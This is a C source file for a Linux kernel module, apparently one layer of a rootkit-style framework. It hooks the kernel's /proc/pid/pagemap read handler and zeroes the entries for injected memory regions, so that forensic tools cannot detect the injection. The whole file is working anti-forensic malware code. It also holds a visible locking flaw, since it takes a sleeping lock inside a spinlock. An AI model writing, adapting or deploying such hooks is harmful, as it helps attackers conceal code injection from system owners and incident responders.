// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: /proc/pid/pagemap Filtering
 * 
 * CRITICAL LAYER - pagemap reveals page frame numbers and can be used
 * to detect injected memory regions. Complete zeroing of pagemap entries
 * for injected pages required.
 */

#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/mm.h>
#include <linux/sched.h>
#include "singularity_core.h"

// ============================================================================
// Constants
// ============================================================================

#define PAGEMAP_ENTRY_SIZE 8

// ============================================================================
// Pagemap Read Filtering
// ============================================================================

static ssize_t (*orig_pagemap_read)(struct file *file, char __user *buf,
				    size_t count, loff_t *ppos);

static pid_t get_pid_from_pagemap(struct file *file)
{
	struct dentry *parent;
	int pid = 0;

	if (!file || !file->f_path.dentry)
		return 0;
	parent = file->f_path.dentry->d_parent;
	if (!parent || !parent->d_name.name)
		return 0;
	if (kstrtoint(parent->d_name.name, 10, &pid) < 0)
		return 0;
	return (pid_t)pid;
}

static ssize_t hooked_pagemap_read(struct file *file, char __user *buf,
				   size_t count, loff_t *ppos)
{
	struct pm_clear {
		unsigned long off;
		unsigned long len;
	};
	ssize_t rc;
	pid_t pid;
	unsigned long start_vpn, end_vpn;
	struct pm_clear *ranges;
	size_t nr = 0, i;
	struct sg_entry *e;
	unsigned long irq_flags;
	struct mm_struct *mm;
	struct vm_area_struct *vma;
	bool vma_found;

	if (!orig_pagemap_read)
		return -EINVAL;

	rc = orig_pagemap_read(file, buf, count, ppos);
	if (rc <= 0 || !ppos)
		return rc;

	pid = get_pid_from_pagemap(file);
	if (!sg_gate_entry(pid, current->tgid, HK_FLAG_PAGEMAP))
		return rc;

	// Get target mm for VMA validation
	{
		struct pid *pidp = find_get_pid(pid);
		struct task_struct *task = pidp ? get_pid_task(pidp, PIDTYPE_PID) : NULL;

		mm = task ? get_task_mm(task) : NULL;
		if (task)
			put_task_struct(task);
		if (pidp)
			put_pid(pidp);
	}
	if (!mm)
		return rc;

	ranges = kmalloc_array(SG_MAX_ENTRIES, sizeof(*ranges), GFP_KERNEL);
	if (!ranges) {
		mmput(mm);
		return rc;
	}

	end_vpn = (unsigned long)(*ppos / PAGEMAP_ENTRY_SIZE);
	start_vpn = (unsigned long)((*ppos - rc) / PAGEMAP_ENTRY_SIZE);

	spin_lock_irqsave(&g_entries_lock, irq_flags);
	list_for_each_entry(e, &g_entries, list) {
		if (e->pid != pid || !(e->flags & HK_FLAG_PAGEMAP) || e->size == 0)
			continue;

		// Validate against actual VMAs
		vma_found = false;
		sg_mmap_read_lock(mm);
		for (struct vm_area_struct *vma = mm->mmap; vma; vma = vma->vm_next) {
			if (vma->vm_start >= e->base && vma->vm_end <= e->base + e->size) {
				vma_found = true;
				break;
			}
		}
		sg_mmap_read_unlock(mm);

		if (!vma_found)
			continue;

		unsigned long e_start_vpn = e->base >> PAGE_SHIFT;
		unsigned long e_end_vpn = (e->base + e->size + PAGE_SIZE - 1) >> PAGE_SHIFT;
		unsigned long ov_s = max(start_vpn, e_start_vpn);
		unsigned long ov_e = min(end_vpn, e_end_vpn);
		if (ov_s < ov_e && nr < SG_MAX_ENTRIES) {
			ranges[nr].off = (ov_s - start_vpn) * PAGEMAP_ENTRY_SIZE;
			ranges[nr].len = (ov_e - ov_s) * PAGEMAP_ENTRY_SIZE;
			nr++;
		}
	}
	spin_unlock_irqrestore(&g_entries_lock, irq_flags);
	mmput(mm);

	for (i = 0; i < nr; i++) {
		if (ranges[i].off + ranges[i].len <= (unsigned long)rc) {
			if (clear_user(buf + ranges[i].off, ranges[i].len))
				;
		}
	}
	if (nr > 0)
		sg_forensic_log(current->pid, "pagemap", "zeroed_pagemap", (int)nr);

	kfree(ranges);
	return rc;
}

int l6_pagemap_install(void)
{
	if (!g_syms.pagemap_fops)
		return -ENOENT;
	return sg_install_hook("l6_pagemap", SG_HOOK_FNPTR,
			       &g_syms.pagemap_fops->read, hooked_pagemap_read,
			       (void **)&orig_pagemap_read);
}

void l6_pagemap_uninstall(void)
{
	sg_uninstall_hook("l6_pagemap");
}